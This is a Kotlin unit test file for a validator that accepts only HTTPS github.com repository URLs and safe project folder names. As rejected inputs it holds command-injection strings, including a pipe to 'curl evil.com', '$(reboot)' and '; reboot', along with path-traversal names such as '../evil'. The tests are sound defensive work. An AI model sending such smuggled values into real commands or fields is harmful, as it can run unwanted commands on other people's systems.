package com.dorai.ai.source

import kotlin.test.Test
import kotlin.test.assertFalse
import kotlin.test.assertTrue

class GitUrlValidatorTest {

    @Test
    fun `valid https GitHub com URL returns true`() = assertTrue(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/repo"),
    )

    @Test
    fun `http GitHub com URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("http://github.com/owner/repo"),
    )

    @Test
    fun `bare GitHub com URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("github.com/owner/repo"),
    )

    @Test
    fun `valid GitHub com URL with dot-git suffix returns true`() = assertTrue(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/repo.git"),
    )

    @Test
    fun `www GitHub com URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://www.github.com/owner/repo"),
    )

    @Test
    fun `URL with pipe injection returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/repo|curl evil.com"),
    )

    @Test
    fun `URL with command substitution returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/$(reboot)"),
    )

    @Test
    fun `URL with space and semicolon returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/repo; reboot"),
    )

    @Test
    fun `URL with quote injection returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/repo'\n"),
    )

    @Test
    fun `gitlab com URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://gitlab.com/owner/repo"),
    )

    @Test
    fun `bitbucket org URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://bitbucket.org/owner/repo"),
    )

    @Test
    fun `URL with embedded credentials returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://user:pass@github.com/owner/repo"),
    )

    @Test
    fun `empty URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl(""),
    )

    @Test
    fun `null URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl(null),
    )

    @Test
    fun `blank URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("   "),
    )

    @Test
    fun `random host URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://example.com/owner/repo"),
    )

    @Test
    fun `GitHub Enterprise URL returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.mycompany.com/owner/repo"),
    )

    @Test
    fun `owner segment of dot-dot returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/../repo"),
    )

    @Test
    fun `repo segment of dot-dot returns false`() = assertFalse(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/.."),
    )

    @Test
    fun `repo name containing dots is still accepted`() = assertTrue(
        GitUrlValidator.isValidGitHubUrl("https://github.com/owner/my.repo.name"),
    )

    @Test
    fun `project name is one non-hidden path segment`() {
        assertTrue(GitUrlValidator.isValidProjectName("my-project"))
        // The projects directory can hold folders a guest shell created.
        assertTrue(GitUrlValidator.isValidProjectName("My Project"))

        assertFalse(GitUrlValidator.isValidProjectName(".hidden"))
        assertFalse(GitUrlValidator.isValidProjectName(".."))
        assertFalse(GitUrlValidator.isValidProjectName("../evil"))
        assertFalse(GitUrlValidator.isValidProjectName("a/b"))
        assertFalse(GitUrlValidator.isValidProjectName("a\\b"))
        assertFalse(GitUrlValidator.isValidProjectName("line\nbreak"))
        assertFalse(GitUrlValidator.isValidProjectName(""))
        assertFalse(GitUrlValidator.isValidProjectName(null))
    }

    @Test
    fun `project name must be a valid folder on windows too`() {
        listOf("a:b", "a?b", "a*b", "a|b", "a<b", "a>b", "a\"b").forEach { name ->
            assertFalse(GitUrlValidator.isValidProjectName(name), name)
        }
        // Windows strips these, so two projects would collide.
        assertFalse(GitUrlValidator.isValidProjectName("project."))
        assertFalse(GitUrlValidator.isValidProjectName("project "))
        // Device names cannot be folders on Windows, even with an extension.
        assertFalse(GitUrlValidator.isValidProjectName("CON"))
        assertFalse(GitUrlValidator.isValidProjectName("nul.txt"))
        assertFalse(GitUrlValidator.isValidProjectName("COM1"))
        // A name that merely starts with a device name is fine.
        assertTrue(GitUrlValidator.isValidProjectName("console"))
        assertTrue(GitUrlValidator.isValidProjectName("com10"))
    }
}
